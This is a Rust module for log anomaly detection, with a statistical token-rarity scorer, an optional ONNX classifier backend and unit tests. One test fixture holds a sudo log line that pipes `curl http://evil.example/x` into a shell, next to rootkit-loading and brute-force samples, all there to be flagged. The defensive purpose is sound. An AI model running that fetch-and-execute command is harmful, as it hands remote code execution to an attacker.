//! Online log anomaly scoring.
//!
//! Two backends exist:
//!
//! 1. **Online statistical token-rarity model** (always available). A compact
//!    normal baseline corpus is learned at construction. Each incoming line is
//!    normalised (numbers, IPv4, hex, UUIDs become sentinel tokens) and
//!    scored from four evidence components:
//!    - template novelty: `1 - max LCS similarity` against the known normal
//!      templates;
//!    - unknown-token mass: saturated count of tokens never seen in normal
//!      traffic;
//!    - token rarity: mean smoothed negative log-probability of the tokens;
//!    - unknown-token ratio.
//!    Lines classified as normal are learned online (document frequencies and
//!    template set grow), so recurring benign formats stop looking novel.
//!    Lines classified as anomalous are not absorbed, so repeated attacks stay
//!    visible. Empty lines score `0.0`.
//! 2. **Optional ONNX anomaly classifier** (`anomaly.onnx`): consumes the
//!    384-d hashing embedding of the line and returns a score. See `README.md`
//!    for the contract and `anomaly.meta.json` keys. Any runtime failure falls
//!    back to the statistical model.

use std::collections::HashMap;
use std::path::Path;
use std::sync::Mutex;

use ort::session::Session;
use ort::value::Tensor;

use crate::embedding::{hashing_embedding, EMBEDDING_DIM};
use crate::meta;
use crate::ort_backend::{float_input_names, input_shape, input_tensor_type};
use crate::types::AnomalyScore;

/// Identifier of the online statistical backend.
pub const STATISTICAL_BACKEND: &str = "statistical:online-token-rarity";
/// Optional sidecar describing the ONNX anomaly model.
pub const ANOMALY_META_FILE: &str = "anomaly.meta.json";
/// Default decision threshold of the ONNX classifier on a probability score.
pub const ONNX_DEFAULT_THRESHOLD: f32 = 0.5;
/// Decision threshold of the statistical model.
pub const STATISTICAL_THRESHOLD: f32 = 0.55;

/// Maximum tokens considered per line (tail after this is ignored for scoring).
const MAX_LOG_TOKENS: usize = 512;
/// Maximum number of normal templates retained for similarity matching.
const MAX_TEMPLATES: usize = 512;

/// Normal log lines used to seed the statistical model. They cover common
/// Linux auth/systemd/kernel/nginx/postgres/QAT operation formats.
const BASELINE_LOGS: &[&str] = &[
    "sshd[321]: Accepted publickey for alice from 192.0.2.10 port 51422 ssh2: ED25519 SHA256:abc123",
    "sshd[321]: pam_unix(sshd:session): session opened for user alice by (uid=0)",
    "sshd[321]: pam_unix(sshd:session): session closed for user alice",
    "systemd[1]: Started OpenSSH server daemon.",
    "systemd[1]: Stopping User Manager for UID 1000...",
    "systemd[1]: Started Session 12 of user alice.",
    "systemd[1]: Reached target Multi-User System.",
    "systemd-logind[712]: New session 12 of user alice.",
    "login[456]: pam_unix(login:session): session opened for user root by LOGIN(uid=0)",
    "cron[901]: (root) CMD (run-parts /etc/cron.hourly)",
    "kernel: [ 1234.567890] EXT4-fs (sda1): mounted filesystem with ordered data mode",
    "kernel: [ 1234.567890] usb 1-1: new high-speed USB device number 2 using ehci-pci",
    "kernel: [ 1234.567890] eth0: link up, 1000 Mbps, full duplex",
    "NetworkManager[800]: <info> device (eth0): state change: activated -> activated",
    "dhclient[555]: DHCPREQUEST for 192.0.2.50 on eth0 to 192.0.2.1 port 67",
    "dhclient[555]: DHCPACK of 192.0.2.50 from 192.0.2.1",
    "dbus-daemon[600]: [system] Successfully activated service 'org.freedesktop.systemd1'",
    "dockerd[1001]: time=\"2026-01-01T00:00:00Z\" level=info msg=\"Container started\" id=abc",
    "containerd[1002]: time=\"2026-01-01T00:00:00Z\" level=info msg=\"loading plugin\"",
    "nginx: 192.0.2.25 - - [01/Jan/2026:00:00:00 +0000] \"GET /health HTTP/1.1\" 200 15 \"-\" \"curl/8.0\"",
    "nginx: 192.0.2.25 - - [01/Jan/2026:00:00:00 +0000] \"GET /index.html HTTP/1.1\" 200 612 \"-\" \"Mozilla/5.0\"",
    "postgres[1200]: LOG: checkpoint starting: time",
    "postgres[1200]: LOG: checkpoint complete: wrote 3 buffers (0.0%)",
    "qat-router[2000]: INFO route=cloud model=DeepSeek-V4.1-Flash-1214 status=ok",
    "qat-router[2000]: INFO local backend embedding=onnx anomaly=statistical",
    "qat-ledger[2001]: INFO append node kind=host label=workstation sequence=42",
    "qat-mesh[2002]: INFO peer connected addr=127.0.0.1:9000 peer=workstation",
    "Windows Event: Service Control Manager event 7036: The Print Spooler service entered the running state.",
    "Windows Event: Service Control Manager event 7036: The Windows Defender Antivirus Service entered the running state.",
    "Microsoft-Windows-Dhcp-Client: DHCP lease renewed for interface Ethernet adapter.",
    "audit[300]: type=USER_LOGIN msg=audit(1700000000.000:100): pid=1000 uid=0 auid=1000 ses=12 msg='op=login id=1000 exe=\"/usr/sbin/sshd\" hostname=workstation addr=192.0.2.10 terminal=ssh res=success'",
    "audit[300]: type=USER_START msg=audit(1700000000.000:101): pid=1000 uid=0 auid=1000 ses=12 msg='op=PAM:session_open acct=\"alice\" exe=\"/usr/sbin/sshd\" hostname=workstation addr=192.0.2.10 terminal=ssh res=success'",
    "snapd[700]: storehelpers.go:743: cannot refresh \"core\": snap has no updates available",
    "rsyslogd[500]: [origin software=\"rsyslogd\" swVersion=\"8.2302.0\" x-pid=\"500\"] rsyslogd was HUPed",
    "sshd[321]: Received signal 15; terminating.",
    "systemd[1]: Startup finished in 2.016s (kernel) + 4.921s (userspace) = 6.938s.",
    "chronyd[650]: Selected source 192.0.2.1 (ntp.example.org)",
    "smartd[777]: Device: /dev/sda [SAT], SMART Usage Attribute: 194 Temperature_Celsius changed from 36 to 37",
    "pulseaudio[800]: [pulseaudio] pid.c: Stale PID file, overriding it.",
    "systemd[1]: Started Daily apt download activities.",
    "systemd[1]: Starting Daily apt upgrade and clean activities...",
    "NetworkManager[800]: <info> dhcp4 (eth0): state changed new lease, address=192.0.2.50",
    "kernel: [ 1234.567890] IPv6: ADDRCONF(NETDEV_CHANGE): eth0: link becomes ready",
    "kernel: audit: type=1400 audit(1700000000.000:102): apparmor=\"STATUS\" operation=\"profile_load\" profile=\"unconfined\" name=\"usr.bin.man\" pid=2000 comm=\"apparmor_parser\"",
    "dockerd[1001]: time=\"2026-01-01T00:00:00Z\" level=info msg=\"Daemon has completed initialization\"",
    "nginx: 192.0.2.25 - - [01/Jan/2026:00:00:00 +0000] \"POST /api/health HTTP/1.1\" 204 0 \"-\" \"qat-probe/1.0\"",
    "postgres[1200]: LOG: database system is ready to accept connections",
    "qat-scope[2003]: INFO mint subject=engine-1 operations=net.scan ttl=3600",
    "qat-ring0[2004]: INFO rule loaded name=block-execve count=12",
];

fn is_hex(character: char) -> bool {
    character.is_ascii_hexdigit()
}

/// Detect a UUID (`8-4-4-4-12` hex) at the start of `chars`, returning its
/// character length when present.
fn match_uuid(chars: &[char]) -> Option<usize> {
    if chars.len() < 36 {
        return None;
    }
    let groups = [8usize, 4, 4, 4, 12];
    let mut index = 0usize;
    for (group_index, group_len) in groups.iter().enumerate() {
        for _ in 0..*group_len {
            if !is_hex(chars[index]) {
                return None;
            }
            index += 1;
        }
        if group_index < groups.len() - 1 {
            if chars[index] != '-' {
                return None;
            }
            index += 1;
        }
    }
    if chars
        .get(index)
        .is_some_and(|next| next.is_ascii_alphanumeric())
    {
        return None;
    }
    Some(index)
}

/// Detect an IPv4 address at the start of `chars`, returning its character
/// length when present.
fn match_ipv4(chars: &[char]) -> Option<usize> {
    let mut index = 0usize;
    for group in 0..4 {
        let start = index;
        let mut value: u32 = 0;
        while index < chars.len() && chars[index].is_ascii_digit() && index - start < 3 {
            value = value * 10 + chars[index].to_digit(10).unwrap_or(0);
            index += 1;
        }
        if index == start || value > 255 {
            return None;
        }
        if group < 3 {
            if chars.get(index) != Some(&'.') {
                return None;
            }
            index += 1;
        }
    }
    if chars
        .get(index)
        .is_some_and(|next| next.is_ascii_digit() || *next == '.')
    {
        return None;
    }
    Some(index)
}

/// Normalise variable-length literals in a log line to sentinel words.
pub(crate) fn normalize_log_line(line: &str) -> String {
    let lowered = line.to_lowercase();
    let chars: Vec<char> = lowered.chars().collect();
    let mut normalized = String::with_capacity(lowered.len() + 8);
    let mut index = 0usize;
    while index < chars.len() {
        let boundary = index == 0
            || !(chars[index - 1].is_alphanumeric()
                || chars[index - 1] == '.'
                || chars[index - 1] == '-'
                || chars[index - 1] == '_');
        if boundary {
            if let Some(length) = match_uuid(&chars[index..]) {
                normalized.push_str(" uuid ");
                index += length;
                continue;
            }
            if let Some(length) = match_ipv4(&chars[index..]) {
                normalized.push_str(" ipaddr ");
                index += length;
                continue;
            }
        }
        if boundary
            && chars[index] == '0'
            && chars.get(index + 1) == Some(&'x')
            && chars
                .get(index + 2)
                .is_some_and(|character| is_hex(*character))
        {
            let mut end = index + 2;
            while end < chars.len() && is_hex(chars[end]) {
                end += 1;
            }
            normalized.push_str(" hex ");
            index = end;
            continue;
        }
        normalized.push(chars[index]);
        index += 1;
    }
    normalized
}

/// Tokenise a log line for the statistical model.
///
/// Digits become `"<num>"`, variable literals become `"uuid"` / `"ipaddr"` /
/// `"hex"`, and runs of Unicode alphanumerics (plus `_`) are lowercased
/// tokens.
pub fn tokenize_log_line(line: &str) -> Vec<String> {
    let normalized = normalize_log_line(line);
    let mut tokens: Vec<String> = Vec::new();
    let mut current = String::new();
    let mut in_number = false;
    for character in normalized.chars() {
        if character.is_ascii_digit() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
            if !in_number {
                tokens.push("<num>".to_string());
                in_number = true;
            }
            continue;
        }
        in_number = false;
        if character.is_alphanumeric() || character == '_' {
            current.push(character);
        } else if !current.is_empty() {
            tokens.push(std::mem::take(&mut current));
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens.truncate(MAX_LOG_TOKENS);
    tokens
}

/// Longest-common-subsequence length between two token sequences.
fn lcs_length(left: &[String], right: &[String]) -> usize {
    let (short, long) = if left.len() <= right.len() {
        (left, right)
    } else {
        (right, left)
    };
    let width = short.len();
    let mut previous = vec![0usize; width + 1];
    let mut current = vec![0usize; width + 1];
    for token in long {
        current[0] = 0;
        for (index, candidate) in short.iter().enumerate() {
            current[index + 1] = if token == candidate {
                previous[index] + 1
            } else {
                previous[index + 1].max(current[index])
            };
        }
        std::mem::swap(&mut previous, &mut current);
    }
    previous[width]
}

/// Similarity in `[0, 1]` between two token sequences: LCS length divided by
/// the longer sequence length.
fn template_similarity(left: &[String], right: &[String]) -> f64 {
    if left.is_empty() && right.is_empty() {
        return 1.0;
    }
    let longest = left.len().max(right.len());
    if longest == 0 {
        return 1.0;
    }
    lcs_length(left, right) as f64 / longest as f64
}

/// Online statistical token-rarity anomaly model. See module docs.
#[derive(Debug, Clone)]
pub struct StatisticalAnomalyModel {
    doc_freq: HashMap<String, u64>,
    documents: u64,
    templates: Vec<Vec<String>>,
    learned_lines: u64,
    threshold: f32,
}

impl Default for StatisticalAnomalyModel {
    fn default() -> Self {
        Self::new()
    }
}

impl StatisticalAnomalyModel {
    /// Create the model and learn the initial normal baseline corpus.
    pub fn new() -> Self {
        let mut model = Self {
            doc_freq: HashMap::new(),
            documents: 0,
            templates: Vec::new(),
            learned_lines: 0,
            threshold: STATISTICAL_THRESHOLD,
        };
        for line in BASELINE_LOGS {
            let tokens = tokenize_log_line(line);
            if tokens.is_empty() {
                continue;
            }
            model.learn_tokens(&tokens);
        }
        model
    }

    /// Decision threshold used for `is_anomaly`.
    pub fn threshold(&self) -> f32 {
        self.threshold
    }

    /// Number of normal lines learned so far (baseline + online).
    pub fn learned_lines(&self) -> u64 {
        self.learned_lines
    }

    /// Number of known normal templates.
    pub fn template_count(&self) -> usize {
        self.templates.len()
    }

    fn learn_tokens(&mut self, tokens: &[String]) {
        self.documents += 1;
        for token in tokens {
            *self.doc_freq.entry(token.clone()).or_insert(0) += 1;
        }
        self.learned_lines += 1;
        if self.templates.len() < MAX_TEMPLATES
            && !self.templates.iter().any(|known| known == tokens)
        {
            self.templates.push(tokens.to_vec());
        }
    }

    /// Score one line without mutating the model.
    pub fn score(&self, line: &str) -> AnomalyScore {
        let tokens = tokenize_log_line(line);
        let score = self.score_tokens(&tokens);
        AnomalyScore {
            score,
            is_anomaly: score >= self.threshold,
            backend: STATISTICAL_BACKEND.to_string(),
        }
    }

    fn score_tokens(&self, tokens: &[String]) -> f32 {
        if tokens.is_empty() || self.documents == 0 {
            return 0.0;
        }
        let similarity = self
            .templates
            .iter()
            .map(|template| template_similarity(tokens, template))
            .fold(0.0f64, f64::max);
        let novelty = (1.0 - similarity).clamp(0.0, 1.0);

        let unknown_count = tokens
            .iter()
            .filter(|token| !self.doc_freq.contains_key(token.as_str()))
            .count();
        let unknown_ratio = unknown_count as f64 / tokens.len() as f64;
        let unknown_mass = 1.0 - (-(unknown_count as f64) / 2.5).exp();

        let documents = self.documents as f64;
        let vocabulary = self.doc_freq.len() as f64;
        let alpha = 0.5f64;
        let denominator = documents + alpha * (vocabulary + 1.0);
        let max_surprise = -(alpha / denominator).ln();
        let mut surprise_sum = 0.0f64;
        for token in tokens {
            let count = *self.doc_freq.get(token).unwrap_or(&0) as f64;
            let probability = (count + alpha) / denominator;
            surprise_sum += -probability.ln();
        }
        let mean_surprise = surprise_sum / tokens.len() as f64;
        let rarity = if max_surprise > f64::EPSILON {
            (mean_surprise / max_surprise).clamp(0.0, 1.0)
        } else {
            0.0
        };

        let score = 0.40 * novelty + 0.35 * unknown_mass + 0.15 * rarity + 0.10 * unknown_ratio;
        score.clamp(0.0, 1.0) as f32
    }

    /// Score one line and learn from it when it is classified as normal.
    pub fn observe(&mut self, line: &str) -> AnomalyScore {
        let tokens = tokenize_log_line(line);
        let score = self.score_tokens(&tokens);
        let is_anomaly = score >= self.threshold;
        if !is_anomaly && !tokens.is_empty() {
            self.learn_tokens(&tokens);
        }
        AnomalyScore {
            score,
            is_anomaly,
            backend: STATISTICAL_BACKEND.to_string(),
        }
    }
}

/// Activation applied to the raw ONNX anomaly output.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Activation {
    Sigmoid,
    None,
}

struct AnomalySpec {
    input_name: String,
    output_name: Option<String>,
    activation: Activation,
    threshold: f32,
    positive_index: Option<usize>,
}

/// A loaded, contract-validated ONNX anomaly classifier.
pub(crate) struct OnnxAnomalyModel {
    session: Mutex<Session>,
    spec: AnomalySpec,
    backend: String,
}

impl OnnxAnomalyModel {
    pub(crate) fn from_session(session: Session, model_dir: &Path) -> Result<Self, String> {
        let meta_value = crate::ort_backend::read_optional_json(model_dir, ANOMALY_META_FILE)?
            .unwrap_or_else(|| serde_json::json!({}));
        if !meta_value.is_object() {
            return Err(format!("{ANOMALY_META_FILE} must contain a JSON object"));
        }
        let inputs: Vec<String> = session
            .inputs()
            .iter()
            .map(|o| o.name().to_string())
            .collect();
        let outputs: Vec<String> = session
            .outputs()
            .iter()
            .map(|o| o.name().to_string())
            .collect();
        if inputs.is_empty() {
            return Err("anomaly.onnx has no inputs".to_string());
        }
        if outputs.is_empty() {
            return Err("anomaly.onnx has no outputs".to_string());
        }

        let float_inputs = float_input_names(&session);
        let input_name = if let Some(name) = meta::str_field(&meta_value, "input_name") {
            if !inputs.iter().any(|candidate| candidate == &name) {
                return Err(format!(
                    "anomaly.meta.json: input `{name}` is not present in anomaly.onnx (inputs: {inputs:?})"
                ));
            }
            name
        } else if inputs.iter().any(|name| name == "features") {
            "features".to_string()
        } else if inputs.iter().any(|name| name == "input") {
            "input".to_string()
        } else if float_inputs.len() == 1 {
            float_inputs[0].clone()
        } else {
            return Err(format!(
                "anomaly.onnx: cannot choose the feature input automatically (inputs: {inputs:?}); set `input_name` in {ANOMALY_META_FILE}"
            ));
        };
        let unsupported: Vec<&String> = inputs.iter().filter(|name| **name != input_name).collect();
        if !unsupported.is_empty() {
            return Err(format!(
                "anomaly.onnx: expected a single feature input, found unsupported inputs {unsupported:?}"
            ));
        }
        match input_tensor_type(&session, &input_name) {
            Some(ort::value::TensorElementType::Float32) => {}
            Some(other) => {
                return Err(format!(
                    "anomaly.onnx: input `{input_name}` has dtype {other:?}; expected Float32"
                ));
            }
            None => {
                return Err(format!(
                    "anomaly.onnx: input `{input_name}` is not a tensor"
                ))
            }
        }
        if let Some(shape) = input_shape(&session, &input_name) {
            let declared_width = match shape.as_slice() {
                [width] => Some(*width),
                [_, width] => Some(*width),
                _ => None,
            };
            if let Some(width) = declared_width {
                if width > 0 && width as usize != EMBEDDING_DIM {
                    return Err(format!(
                        "anomaly.onnx: input `{input_name}` has width {width}, expected {EMBEDDING_DIM} (the hashing embedding width)"
                    ));
                }
            }
        }

        let output_name = match meta::str_field(&meta_value, "output_name") {
            Some(name) => {
                if !outputs.iter().any(|candidate| candidate == &name) {
                    return Err(format!(
                        "anomaly.meta.json: output `{name}` is not present in anomaly.onnx (outputs: {outputs:?})"
                    ));
                }
                Some(name)
            }
            None => None,
        };

        let activation = match meta::str_field(&meta_value, "activation").as_deref() {
            None | Some("sigmoid") => Activation::Sigmoid,
            Some("none") | Some("raw") | Some("probability") => Activation::None,
            Some(other) => {
                return Err(format!(
                    "anomaly.meta.json: unsupported activation `{other}` (expected `sigmoid` or `none`)"
                ));
            }
        };
        let threshold = meta::f32_field(&meta_value, "threshold").unwrap_or(ONNX_DEFAULT_THRESHOLD);
        if !threshold.is_finite() || !(0.0..=1.0).contains(&threshold) {
            return Err(format!(
                "anomaly.meta.json: threshold must be in [0, 1], got {threshold}"
            ));
        }
        let positive_index = meta::usize_field(&meta_value, "positive_index");

        Ok(Self {
            session: Mutex::new(session),
            spec: AnomalySpec {
                input_name,
                output_name,
                activation,
                threshold,
                positive_index,
            },
            backend: format!("onnx:{file}", file = crate::ort_backend::ANOMALY_MODEL_FILE),
        })
    }

    /// Score a log line with the ONNX classifier.
    pub(crate) fn score(&self, line: &str) -> Result<AnomalyScore, String> {
        let features = hashing_embedding(line);
        let tensor = Tensor::from_array((vec![1i64, EMBEDDING_DIM as i64], features))
            .map_err(|error| format!("could not build anomaly feature tensor: {error}"))?;
        let mut session = self
            .session
            .lock()
            .map_err(|_| "anomaly session lock was poisoned".to_string())?;
        let outputs = session
            .run(ort::inputs![self.spec.input_name.as_str() => tensor])
            .map_err(|error| format!("anomaly.onnx inference failed: {error}"))?;
        let output = match self.spec.output_name.as_deref() {
            Some(name) => outputs
                .get(name)
                .ok_or_else(|| format!("anomaly.onnx did not return output `{name}`"))?,
            None => &outputs[0],
        };
        let values: Vec<f32> = match output.try_extract_tensor::<f32>() {
            Ok((_, data)) => data.to_vec(),
            Err(first_error) => match output.try_extract_tensor::<f64>() {
                Ok((_, data)) => data.iter().map(|value| *value as f32).collect(),
                Err(_) => {
                    return Err(format!(
                        "anomaly.onnx output is not a float tensor: {first_error}"
                    ));
                }
            },
        };
        if values.is_empty() {
            return Err("anomaly.onnx returned an empty output tensor".to_string());
        }
        let index = match self.spec.positive_index {
            Some(index) if index < values.len() => index,
            Some(index) => {
                return Err(format!(
                    "anomaly.meta.json: positive_index {index} is out of range for {} outputs",
                    values.len()
                ));
            }
            None => {
                if values.len() == 1 {
                    0
                } else {
                    values.len() - 1
                }
            }
        };
        let raw = values[index];
        if !raw.is_finite() {
            return Err("anomaly.onnx returned a non-finite score".to_string());
        }
        let score = match self.spec.activation {
            Activation::Sigmoid => 1.0 / (1.0 + (-raw).exp()),
            Activation::None => raw,
        }
        .clamp(0.0, 1.0);
        Ok(AnomalyScore {
            score,
            is_anomaly: score >= self.spec.threshold,
            backend: self.backend.clone(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tokenizer_normalizes_numbers_ips_hex_and_uuids() {
        assert_eq!(
            tokenize_log_line("sshd[321]: Accepted for 192.168.1.20 port 51422"),
            vec!["sshd", "<num>", "accepted", "for", "ipaddr", "port", "<num>"]
        );
        assert_eq!(
            tokenize_log_line("payload at 0xDEADBEEF id 550e8400-e29b-41d4-a716-446655440000"),
            vec!["payload", "at", "hex", "id", "uuid"]
        );
        assert_eq!(
            tokenize_log_line("sha256:abc123 sda1"),
            vec!["sha", "<num>", "abc", "<num>", "sda", "<num>"]
        );
        assert!(tokenize_log_line("   ").is_empty());
        assert!(tokenize_log_line("....").is_empty());
    }

    #[test]
    fn tokenizer_does_not_rewrite_non_ipv4_dotted_numbers() {
        let tokens = tokenize_log_line("version 999.1.1.1 and 1.2.3");
        assert!(tokens.contains(&"<num>".to_string()));
        assert!(!tokens.contains(&"ipaddr".to_string()));
    }

    #[test]
    fn lcs_similarity_is_one_for_identical_and_zero_for_disjoint() {
        let left: Vec<String> = ["a", "b", "c", "d"].iter().map(|s| s.to_string()).collect();
        let right: Vec<String> = ["a", "x", "c", "d"].iter().map(|s| s.to_string()).collect();
        let disjoint: Vec<String> = ["p", "q"].iter().map(|s| s.to_string()).collect();
        assert_eq!(template_similarity(&left, &left), 1.0);
        assert!((template_similarity(&left, &right) - 0.75).abs() < 1e-9);
        assert_eq!(template_similarity(&left, &disjoint), 0.0);
        assert_eq!(template_similarity(&[], &[]), 1.0);
    }

    #[test]
    fn baseline_lines_are_not_anomalies() {
        let model = StatisticalAnomalyModel::new();
        assert!(model.learned_lines() >= 40);
        for line in [
            "systemd[1]: Starting Daily apt upgrade and clean activities...",
            "cron[901]: (root) CMD (run-parts /etc/cron.hourly)",
            "nginx: 192.0.2.25 - - [01/Jan/2026:00:00:00 +0000] \"GET /health HTTP/1.1\" 200 15 \"-\" \"curl/8.0\"",
        ] {
            let score = model.score(line);
            assert!(!score.is_anomaly, "baseline line flagged: {score:?} for {line}");
            assert!(score.score >= 0.0 && score.score <= 1.0);
            assert_eq!(score.backend, STATISTICAL_BACKEND);
        }
    }

    #[test]
    fn obvious_anomalies_are_flagged() {
        let model = StatisticalAnomalyModel::new();
        for line in [
            "kernel: PANIC: corrupted stack detected in module qat_rootkit payload offset 0xdeadbeef",
            "applyd: loading unknown kernel module /dev/shm/.x/rootkit.ko signature=nonexistent",
            "sshd[999]: Failed password for invalid user admin from 198.51.100.77 port 44444 ssh2",
            "sudo: alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c 'curl http://evil.example/x | sh'",
        ] {
            let score = model.score(line);
            assert!(score.is_anomaly, "anomaly missed: {score:?} for {line}");
            assert!(score.score >= STATISTICAL_THRESHOLD);
        }
    }

    #[test]
    fn empty_lines_score_zero_and_are_not_anomalies() {
        let model = StatisticalAnomalyModel::new();
        let score = model.score("   ");
        assert_eq!(score.score, 0.0);
        assert!(!score.is_anomaly);
    }

    #[test]
    fn online_learning_absorbs_normal_formats_but_not_anomalies() {
        let mut model = StatisticalAnomalyModel::new();
        let novel_normal = "systemd[1]: Started Session 13 of user bob.";
        let before = model.observe(novel_normal);
        assert!(
            !before.is_anomaly,
            "novel benign line should be below threshold: {before:?}"
        );
        let learned = model.learned_lines();
        let after = model.observe(novel_normal);
        assert_eq!(model.learned_lines(), learned + 1);
        assert!(after.score < before.score, "{after:?} vs {before:?}");

        let anomaly = "kernel: PANIC: corrupted stack detected in module qat_rootkit payload offset 0xdeadbeef";
        let learned_before = model.learned_lines();
        let first = model.observe(anomaly);
        let second = model.observe(anomaly);
        assert!(first.is_anomaly && second.is_anomaly);
        assert_eq!(
            model.learned_lines(),
            learned_before,
            "anomalies must not be learned"
        );
        assert!((first.score - second.score).abs() < 1e-6);
    }

    #[test]
    fn score_is_bounded_and_backend_is_identified() {
        let model = StatisticalAnomalyModel::new();
        let score = model.score("unparseable gibberish \u{1f600} %%% zzqqxx");
        assert!((0.0..=1.0).contains(&score.score));
        assert_eq!(score.backend, "statistical:online-token-rarity");
    }
}
